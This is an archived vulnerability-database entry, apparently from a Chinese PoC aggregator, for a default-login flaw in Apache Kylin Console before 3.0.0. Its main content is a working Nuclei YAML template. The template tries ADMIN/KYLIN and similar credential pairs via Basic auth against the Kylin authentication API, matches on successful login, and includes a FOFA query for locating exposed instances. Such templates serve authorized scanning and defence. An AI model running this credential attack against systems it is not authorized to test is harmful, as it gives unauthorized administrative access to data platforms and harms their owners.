---
title: 'kylin-default-login: Apache Kylin Console - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Kylin Console
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/kylin-default-login.yaml
biupoc_url: https://poc.biu.life/ti/sgKz1s9BjRNH2N8dSSteWRPzodxcWQHWdjcmWPlOliDduktbRP9tqdaeT4W6ClWNJu5Oq7v-W1acFawksQQBUR947-PvobUkiw
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/7966
- https://kylin.apache.org/docs/quickstart/intro/
- https://kylin.apache.org/docs/operations/access-control/user_management/
- https://s4e.io/tools/apache-kylin-default-login-scanner
- https://kyligence.io/resources/apache-kylin-quick-start-guide/
- https://kylin.apache.org/docs/3.1.3/install/
- https://kylin.apache.org/docs/2.4.0/install/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/kylin-default-login.yaml
---

# kylin-default-login: Apache Kylin Console - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sgKz1s9BjRNH2N8dSSteWRPzodxcWQHWdjcmWPlOliDduktbRP9tqdaeT4W6ClWNJu5Oq7v-W1acFawksQQBUR947-PvobUkiw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Kylin Console
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The default password for the Apache Kylin Console is KYLIN for the ADMIN user in Kylin versions before 3.0.0.

## PoC

```yaml
id: kylin-default-login

info:
  name: Apache Kylin Console - Default Login
  author: SleepingBag945
  severity: high
  description: |
    The default password for the Apache Kylin Console is KYLIN for the ADMIN user in Kylin versions before 3.0.0.
  reference:
    - https://github.com/hanc00l/pocGoby2Xray/blob/main/xraypoc/Apache_Kylin_Console_Default_password.yml
    - https://github.com/Wker666/Demo/blob/main/script/%E6%BC%8F%E6%B4%9E%E6%8E%A2%E6%B5%8B/Kylin/Apache%20Kylin%20Console%20%E6%8E%A7%E5%88%B6%E5%8F%B0%E5%BC%B1%E5%8F%A3%E4%BB%A4.wker
  classification:
    cpe: cpe:2.3:a:apache:kylin:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 6
    vendor: apache
    product: kylin
    fofa-query: app="APACHE-kylin"
  tags: kylin,default-login,apache,vuln

http:
  - raw:
      - |
        GET /kylin/api/user/authentication  HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    attack: clusterbomb
    payloads:
      username:
        - ADMIN
        - admin
      password:
        - KYLIN
        - kylin
        - 123456
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"userDetails":'
          - '"username":'
          - '"password":'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502204608320d32af1c6a45e89e3106054f0a17e52225a9a90e303e69141e81ec6b3c022100b1714c0c681d0ac28e50e639a63cb2f5727a49a5bdad48b4e0379ba4f2616d6f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kylin-default-login-apache-kylin-console-default-login.yaml`](../../pocs/2025/2025_kylin-default-login-apache-kylin-console-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/issues/7966
- https://kylin.apache.org/docs/quickstart/intro/
- https://kylin.apache.org/docs/operations/access-control/user_management/
- https://s4e.io/tools/apache-kylin-default-login-scanner
- https://kyligence.io/resources/apache-kylin-quick-start-guide/
- https://kylin.apache.org/docs/3.1.3/install/
- https://kylin.apache.org/docs/2.4.0/install/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/kylin-default-login.yaml
